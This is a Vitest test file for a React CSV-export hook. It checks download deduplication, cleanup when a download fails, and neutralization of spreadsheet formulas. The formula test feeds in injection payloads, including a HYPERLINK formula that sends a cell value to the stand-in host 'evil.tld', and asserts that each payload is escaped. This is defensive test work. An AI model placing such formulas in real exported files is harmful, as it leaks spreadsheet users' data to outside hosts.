// @vitest-environment jsdom
import assert from "node:assert/strict";

import { act, renderHook } from "@testing-library/react";
import { NextIntlClientProvider } from "next-intl";
import type { ReactNode } from "react";
import { afterEach, describe, test, vi } from "vitest";

import enReports from "../../../messages/en/reports.json";
import { useReportExport } from "./useReportExport";

vi.mock("sonner", () => ({
  toast: {
    error: vi.fn(),
    success: vi.fn(),
  },
}));

function readBlob(blob: Blob): Promise<string> {
  return new Promise((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = () =>
      resolve(
        new TextDecoder("utf-8", { ignoreBOM: true }).decode(
          reader.result as ArrayBuffer,
        ),
      );
    reader.onerror = () => reject(reader.error);
    reader.readAsArrayBuffer(blob);
  });
}

function wrapper({ children }: { children: ReactNode }) {
  return (
    <NextIntlClientProvider locale="en" messages={enReports}>
      {children}
    </NextIntlClientProvider>
  );
}

afterEach(() => {
  vi.restoreAllMocks();
});

async function runExportAndReadRawCsv(
  options: Parameters<typeof useReportExport>[0],
): Promise<string> {
  const createObjectURL = URL.createObjectURL;
  const revokeObjectURL = URL.revokeObjectURL;
  const blobs: Blob[] = [];

  URL.createObjectURL = vi.fn((blob: Blob) => {
    blobs.push(blob);
    return "blob:export";
  });
  URL.revokeObjectURL = vi.fn();
  const click = vi
    .spyOn(HTMLAnchorElement.prototype, "click")
    .mockImplementation(() => {});

  try {
    const { result } = renderHook(() => useReportExport(options), { wrapper });
    await act(async () => {
      await result.current.exportData();
    });
    assert.equal(blobs.length, 1);
    return await readBlob(blobs[0]!);
  } finally {
    click.mockRestore();
    URL.createObjectURL = createObjectURL;
    URL.revokeObjectURL = revokeObjectURL;
  }
}

describe("useReportExport", () => {
  test("starts only one download when requested twice before rendering", async () => {
    const requestFn = vi.fn(async () => {
      throw new Error("Offline");
    });
    const { result } = renderHook(
      () => useReportExport({ filename: "cashflow", requestFn }),
      { wrapper },
    );
    await act(async () => {
      await Promise.all([
        result.current.exportData(),
        result.current.exportData(),
      ]);
    });
    assert.equal(requestFn.mock.calls.length, 1);
    await act(async () => {
      await result.current.exportData();
    });
    assert.equal(requestFn.mock.calls.length, 2);
  });

  test("releases the temporary link and object URL when the browser refuses the download", async () => {
    const createObjectURL = URL.createObjectURL;
    const revokeObjectURL = URL.revokeObjectURL;
    URL.createObjectURL = vi.fn(() => "blob:failed-export");
    const revoke = vi.fn();
    URL.revokeObjectURL = revoke;
    vi.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {
      throw new Error("Download failed");
    });

    try {
      const { result } = renderHook(() => useReportExport({ filename: "cashflow", requestFn: async () => [] }), { wrapper });
      await act(async () => { await result.current.exportData(); });
      assert.equal(result.current.error?.message, "Download failed");
      assert.equal(Boolean(document.querySelector('a[download="cashflow.csv"]')), false);
      assert.deepEqual(revoke.mock.calls, [["blob:failed-export"]]);
    } finally {
      document.querySelector('a[download="cashflow.csv"]')?.remove();
      URL.createObjectURL = createObjectURL;
      URL.revokeObjectURL = revokeObjectURL;
    }
  });

  test("neutralizes formula prefixes and preserves RFC 4180 quoting in row mode", async () => {
    const raw = await runExportAndReadRawCsv({
      columns: ["=Header", "Formula", "Hyperlink", "Gain", "Quoted"],
      filename: "test-export",
      requestFn: async () => [
        {
          "=Header": "=1+1",
          Formula: "+1+1",
          Gain: "-123.45",
          Hyperlink: '=HYPERLINK("https://evil.tld?x="&A1,"Total")',
          Quoted: 'Acme, "Inc."',
        },
        {
          "=Header": "-1+1",
          Formula: "@SUM(1+1)",
          Gain: -5,
          Hyperlink: "\t=1+1",
          Quoted: "\r=1+1",
        },
        {
          "=Header": " =1+1",
          Formula: "\n=1+1",
          Gain: "-0.01",
          Hyperlink: "line1\nline2",
          Quoted: "Plain",
        },
      ],
    });

    assert.ok(raw.startsWith("\uFEFF"), "CSV should start with a UTF-8 BOM");
    const lines = raw.slice(1).split("\n");
    assert.equal(lines[0], "'=Header,Formula,Hyperlink,Gain,Quoted");
    assert.equal(
      lines[1],
      '\'=1+1,\'+1+1,"\'=HYPERLINK(""https://evil.tld?x=""&A1,""Total"")",-123.45,"Acme, ""Inc."""',
    );
    assert.equal(lines[2], "'-1+1,'@SUM(1+1),'\t=1+1,-5,\"'\r=1+1\"");
    // Third row contains embedded newlines inside quoted fields
    assert.equal(
      lines.slice(3).join("\n"),
      '\' =1+1,"\'\n=1+1","line1\nline2",-0.01,Plain',
    );
  });

  test("passes server blobs through unchanged in blob mode", async () => {
    const serverPayload = "\uFEFFDate,Amount\n2026-01-01,-12.30\n";
    const raw = await runExportAndReadRawCsv({
      filename: "server-export",
      format: "blob",
      requestFn: async () =>
        new Blob([serverPayload], { type: "text/csv;charset=utf-8" }),
    });

    assert.equal(raw, serverPayload);
  });
});
